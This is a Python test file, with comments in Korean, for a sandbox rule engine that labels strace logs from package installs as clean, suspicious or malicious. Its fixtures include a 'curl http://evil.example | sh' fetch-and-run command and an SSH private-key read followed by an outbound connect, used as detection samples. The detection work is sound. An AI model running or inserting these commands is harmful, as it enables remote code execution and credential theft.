"""behavior_rules.evaluate_behavior()가 실제 strace 로그 패턴을 올바르게 판정하는지 검증."""

from app.services.sandbox.behavior_rules import evaluate_behavior


def test_clean_install_with_no_signals():
    # 실제 `pip install six==1.16.0`를 샌드박스에서 돌려 받은 trace_log 중 핵심 줄만 축약.
    trace_log = (
        '10  execve("/usr/local/bin/python3", ["pip", "install", "--user"], 0x1) = 0\n'
        '10  openat(AT_FDCWD, "/workspace/input/six-1.16.0-py2.py3-none-any.whl", O_RDONLY) = 3\n'
        '10  openat(AT_FDCWD, "/home/sandboxrunner/.local/lib/python3.12/site-packages/six.py", '
        "O_WRONLY|O_CREAT|O_TRUNC) = 4\n"
    )
    result = evaluate_behavior({"exit_code": 0, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "clean"
    assert result["signals"] == []


def test_network_attempt_is_suspicious_not_malicious():
    trace_log = (
        '10  socket(AF_INET, SOCK_STREAM|SOCK_CLOEXEC, IPPROTO_IP) = 3\n'
        '10  connect(3, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("1.2.3.4")}, 16) '
        "= -1 ENETUNREACH (Network is unreachable)\n"
    )
    result = evaluate_behavior({"exit_code": 1, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "suspicious"
    assert "network_attempt" in result["signals"]


def test_ssh_key_access_is_malicious():
    trace_log = (
        'openat(AT_FDCWD, "/home/sandboxrunner/.ssh/id_rsa", O_RDONLY) = 3\n'
        'connect(3, {sa_family=AF_INET, sin_addr=inet_addr("5.6.7.8")}, 16) = -1 ENETUNREACH\n'
    )
    result = evaluate_behavior({"exit_code": 0, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "malicious"
    assert "sensitive_file_access" in result["signals"]


def test_shell_spawn_is_malicious():
    trace_log = 'execve("/bin/sh", ["/bin/sh", "-c", "curl http://evil.example | sh"], 0x1) = 0\n'
    result = evaluate_behavior({"exit_code": 0, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "malicious"
    assert "shell_or_downloader_spawned" in result["signals"]


def test_timeout_is_suspicious():
    result = evaluate_behavior({"exit_code": None, "trace_log": "", "timed_out": True, "fetch_error": None})
    assert result["verdict"] == "suspicious"
    assert "timeout" in result["signals"]


def test_fetch_error_is_clean_not_malicious():
    # 등록소에서 패키지를 못 받은 건 악성 여부와 무관 — malicious로 단정하면 안 됨.
    result = evaluate_behavior(
        {"exit_code": None, "trace_log": "", "timed_out": False, "fetch_error": "404 Not Found"}
    )
    assert result["verdict"] == "clean"


def test_bare_socket_creation_without_connect_is_not_flagged():
    # 실제 버그 재현: `pip install six`(완전히 정상인 패키지)에서 뒤따르는 connect() 없이
    # `socket(AF_INET6, ...)`만 호출되는 걸 실측으로 확인했다 — IPv6 지원 여부를 확인하는
    # 흔한 런타임 동작으로 보이며, 이것만으로 네트워크 시도로 보면 오탐이다.
    trace_log = "socket(AF_INET6, SOCK_STREAM|SOCK_CLOEXEC, IPPROTO_IP) = 3\n"
    result = evaluate_behavior({"exit_code": 0, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "clean"
    assert "network_attempt" not in result["signals"]


def test_pycache_write_denied_alone_is_clean_not_a_signal():
    # 실제 버그 재현 2: EROFS 쓰기 거부를 신호로 쓰려고 했었는데, 완전히 정상인 패키지에서
    # __pycache__ 바이트코드 캐싱 시도가 전부 이 패턴으로 잡혀 거의 모든 정상 설치에서
    # 나타나는 순수 노이즈였다(TROUBLESHOOTING.md 2026-11-28) — 신호 자체를 제거했다.
    trace_log = (
        'openat(AT_FDCWD, "/usr/local/lib/python3.12/__pycache__/six.cpython-312.pyc", '
        "O_WRONLY|O_CREAT|O_EXCL|O_CLOEXEC, 0644) = -1 EROFS (Read-only file system)\n"
    )
    result = evaluate_behavior({"exit_code": 0, "trace_log": trace_log, "timed_out": False, "fetch_error": None})
    assert result["verdict"] == "clean"
    assert result["signals"] == []
    assert result["verdict"] != "malicious"
